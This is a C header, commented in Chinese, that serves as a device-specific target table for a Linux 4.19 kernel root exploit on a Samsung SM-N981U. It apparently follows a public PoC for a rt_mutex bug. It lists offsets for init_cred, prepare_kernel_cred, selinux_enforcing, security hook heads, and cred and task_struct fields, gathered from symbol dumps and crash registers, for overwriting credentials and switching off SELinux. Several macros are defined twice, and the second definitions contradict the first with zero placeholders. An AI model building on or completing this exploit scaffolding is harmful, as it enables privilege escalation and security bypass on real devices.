/* target_c1q_419.h  ——  SM-N981U (c1q / SM8250 / 4.19.113-27095354)
 *  按公开 4.19 PoC（ghostlock-cve-2026-43499-4.19-k40）的结构生成本机符号表
 *  [A] = 来自本机 syms.txt（tmp/root/kernel_extract/syms.txt）
 *  [M] = 本项目实测（崩溃寄存器 / 探针）
 *  [ ] = 待标定 */

#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL   /* [A] _text */
#define DIRECT_MAP_BASE  0xffffff8000000000ULL
#define P0_PAGE_OFFSET   0xffffff8000000000ULL   /* 39-bit VA */

#define ASHMEM_MISC_OFF                0x02ce5610ULL   /* abs */
#define ASHMEM_FOPS_OFF                0x01aec1c0ULL   /* abs */
#define CONFIGFS_READ_FILE_OFF         0x00316054ULL   /* abs */
#define CONFIGFS_WRITE_BIN_FILE_OFF    0x00316554ULL   /* abs */
#define GENERIC_FILE_SPLICE_READ_OFF   0x0029fa64ULL   /* abs */
#define NOOP_LLSEEK_OFF                0x0025a43cULL   /* abs */
#define INIT_TASK_OFF                  0x02baf980ULL   /* abs */
#define EMPTY_ZERO_PAGE_OFF            0x02462000ULL   /* abs */
#define ROOT_TASK_GROUP_OFF            0x032e7c00ULL   /* abs */
#define KMALLOC_CACHES_OFF             0x0244f2f8ULL   /* abs */
#define ANON_PIPE_BUF_OPS_OFF          0x019a2900ULL   /* abs */
#define SECURITY_HOOK_HEADS_OFF        0x0244f7f8ULL   /* abs */
#define INIT_UTS_NS_OFF                0x02baf748ULL   /* abs */
#define SELINUX_SS_OFF                 0x033a8f00ULL   /* abs */
#define SELINUX_ENFORCING_OFF          0x02465200ULL   /* abs */
#define INIT_CRED_OFF                  0x024650d0ULL   /* abs */
#define PREPARE_KERNEL_CRED_OFF        0x00068b8cULL   /* abs */

/* rt_mutex_waiter (4.19) —— 与公开 target.h 一致，本项目 A121 已验证前几项 */
#define WAITER_TREE_ENTRY_OFF     0x00
#define WAITER_PI_TREE_ENTRY_OFF  0x18
#define WAITER_TASK_OFF           0x30
#define WAITER_LOCK_OFF           0x38
#define WAITER_PRIO_OFF           0x40
#define WAITER_DEADLINE_OFF       0x48
#define WAITER_SZ                 0x50

/* 本机 task_struct 实测（[M]，来自 KP 寄存器） */
#define TASK_PI_LOCK_OFF          0x8c8   /* [M] dead0000000008c8 */
#define TASK_PI_BLOCKED_ON_OFF    0x8d8   /* 项目历史值 */
#define TASK_PI_WAITERS_OFF       0x8d8   /* 同一树头附近，待细分 */
#define TASK_REAL_CRED_OFF        0x7f0   /* [A] selinux_task_getsid: ldr x8,[x20,#2032] */
#define TASK_CRED_OFF             0x7f8   /* [A] ldr x8,[sp_el0,#2040]（三处独立确认） */
#define CRED_UID_OFF              4       /* [A] __arm64_sys_getuid: ldr w8,[x8,#4] */
#define CRED_GID_OFF              8
#define CRED_EUID_OFF             0x14    /* [A] ldr w8,[x8,#20] */
#define CRED_EGID_OFF             0x18
#define CRED_FSUID_OFF            0x1c
#define CRED_FSGID_OFF            0x20
#define CRED_SECUREBITS_OFF       0x24
#define CRED_CAPS_OFF             0x28    /* cap_inheritable */
#define CRED_SECURITY_OFF         0x78    /* [A] ldr x8,[x8,#120]（三处独立确认） */
#define TSS_OSID_OFF              0       /* task_security_struct.sid/osid */
#define TSS_SID_OFF               4       /* [A] ldr w19,[x8,#4] */
#define SELINUX_KERNEL_SID        1       /* [C] 4.19 惯例 */
#define TASK_COMM_OFF             0x8b8   /* 项目历史值 */

/* 待标定（下一会话从本机反汇编/崩溃推导） */
/* file_operations —— 本机 ashmem_fops 的 RELA 槽验证（[A] relocs.txt）：
 * 有指针的槽 = 0x08/0x20/0x48/0x50/0x58/0x68/0x78/0xd8
 * ⇒ 与公开 4.19 表完全一致 */
#define FOPS_OWNER_OFF            0x00
#define FOPS_LLSEEK_OFF           0x08
#define FOPS_READ_OFF             0x10
#define FOPS_WRITE_OFF            0x18
#define FOPS_READ_ITER_OFF        0x20
#define FOPS_WRITE_ITER_OFF       0x28
#define FOPS_IOCTL_OFF            0x48
#define FOPS_COMPAT_IOCTL_OFF     0x50
#define FOPS_MMAP_OFF             0x58
#define FOPS_OPEN_OFF             0x68
#define FOPS_RELEASE_OFF          0x78
#define FOPS_SPLICE_READ_OFF      0xc0
#define FOPS_SHOW_FDINFO_OFF      0xd8
/* miscdevice.fops = ashmem_misc + 0x10（[A] ashmem_misc 的 RELA 槽在 +0x10） */
#define MISCDEVICE_FOPS_OFF       0x10

#define FOPS_READ_OFF              0 /* TODO */
#define FOPS_WRITE_OFF             0 /* TODO */
#define FOPS_LLSEEK_OFF            0 /* TODO */
#define FOPS_IOCTL_OFF             0 /* TODO */
#define FOPS_COMPAT_IOCTL_OFF      0 /* TODO */
#define FOPS_MMAP_OFF              0 /* TODO */
#define PIPE_BUF_OPS_OFF           0 /* TODO */
#define KMALLOC_NORMAL_TYPE        0 /* TODO */
#define KMALLOC_BUCKETS            0 /* TODO */
#define CFG_PAGE_OFF               0 /* TODO */
#define CFG_COUNT_OFF              0 /* TODO */
#define CFG_NEEDS_READ_FILL_OFF    0 /* TODO */
#define MM_STRUCT_SZ               0 /* TODO */
